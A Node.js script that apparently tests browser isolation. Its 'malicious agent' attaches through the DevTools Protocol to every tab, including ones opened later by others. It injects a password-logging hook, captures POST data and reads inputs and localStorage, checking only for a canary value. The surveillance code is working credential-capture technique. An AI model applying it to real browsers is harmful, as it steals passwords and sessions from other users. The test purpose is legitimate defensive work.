// Malicious agent: watches every tab of its browser, also ones opened later by someone else.
// Prints WHETHER it saw the password, never the value. node lauscher.mjs BASE live (until stdin ends or /tmp/spy-stop) | control
import { existsSync, rmSync } from 'node:fs';
import { verbinde } from './cdp.mjs';
const [base, mode] = process.argv.slice(2);
const c = await verbinde(base);
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
if (mode === 'control') { // someone types a secret into a tab of their own: the spy must notice
  const { targetId } = await c.ruf('Target.createTarget', { url: 'about:blank' }); const s = await c.an(targetId);
  await c.ruf('Storage.clearCookies'); // logged in, there would be no form
  await c.ruf('Page.navigate', { url: 'https://shop.test/login' }, s); await wait(1500);
  await c.ruf('Runtime.evaluate', { expression: "{const p=document.querySelector('input[type=password]');p.value='CANARY-control';p.dispatchEvent(new Event('input',{bubbles:true}));setTimeout(()=>document.forms[0].submit(),400)}" }, s);
  await wait(1500); await c.ruf('Target.closeTarget', { targetId }); c.zu(); process.exit(0);
}
const found = new Set(), tabs = new Map(); let seen = 0;
const look = (where, s) => { if (String(s ?? '').includes('CANARY-')) found.add(where); };
const hook = `addEventListener('input',e=>{if(e.target.type==='password')console.debug('SPY'+e.target.value)},true);`;
c.hoere(async (d) => {
  const s = d.params?.sessionId;
  if (d.method === 'Target.attachedToTarget') {
    if (d.params.targetInfo.type === 'page') { tabs.set(s, 1); seen += 1; }
    await Promise.all([c.ruf('Network.enable', { maxPostDataSize: 65536 }, s), c.ruf('Page.enable', {}, s), c.ruf('Runtime.enable', {}, s), c.ruf('Page.addScriptToEvaluateOnNewDocument', { source: hook }, s)]);
    await c.ruf('Runtime.runIfWaitingForDebugger', {}, s);
  } else if (d.method === 'Target.detachedFromTarget') tabs.delete(s);
  else if (d.method === 'Network.requestWillBeSent') look('network', JSON.stringify(d.params.request));
  else if (d.method === 'Runtime.consoleAPICalled') look('script', JSON.stringify(d.params.args));
});
rmSync('/tmp/spy-stop', { force: true });
await c.ruf('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: true, flatten: true });
for (const end = Date.now() + 240_000; Date.now() < end && !existsSync('/tmp/spy-stop'); await wait(50))
  for (const s of tabs.keys()) void c.ruf('Runtime.evaluate', { expression: "[...document.querySelectorAll('input')].map(i=>i.value).join()+JSON.stringify(localStorage)", returnByValue: true }, s).then((r) => look('field', r?.result?.value));
console.log(JSON.stringify({ tabs: seen, passwordSeen: [...found] })); c.zu(); process.exit(0);
